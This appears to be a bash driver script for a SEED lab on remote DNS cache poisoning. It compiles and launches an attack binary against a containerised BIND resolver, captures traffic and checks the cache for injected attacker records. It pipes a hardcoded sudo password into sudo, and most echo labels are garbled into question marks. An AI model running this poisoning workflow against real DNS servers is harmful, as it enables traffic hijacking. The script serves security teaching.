#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
cd /home/seed/lab13/remote/volumes || exit 1
python3 gen_dns_request.py > /dev/null 2>&1
python3 gen_dns_response.py > /dev/null 2>&1
gcc -O2 -o attack attack.c || exit 1
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "=== ?? example.com ? NS ??"
c local-dns-server-10.9.0.53 grep -n "example.com" /var/cache/bind/dump.db | head -4

echo "=== ? 4 ???"
c local-dns-server-10.9.0.53 pkill tcpdump 2>/dev/null
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/c.pcap 'udp and dst port 33333'
sleep 1
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 30 ./attack
sleep 5
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "--- ??????? 6?"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/c.pcap -nn 2>&1 | awk '{print $3}' | sort | uniq -c | sort -rn | head -6
echo "--- ?? 3 ?????? 53?"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/c.pcap -nn 2>&1 | grep -v "10.9.0.53" | head -3

echo "=== ?????????"
sleep 26
c local-dns-server-10.9.0.53 rndc dumpdb -cache
echo "--- attacker ???"
c local-dns-server-10.9.0.53 grep -c attacker /var/cache/bind/dump.db
c local-dns-server-10.9.0.53 grep -n attacker /var/cache/bind/dump.db | head -3
c seed-attacker pkill -f attack 2>/dev/null
echo "=== DONE"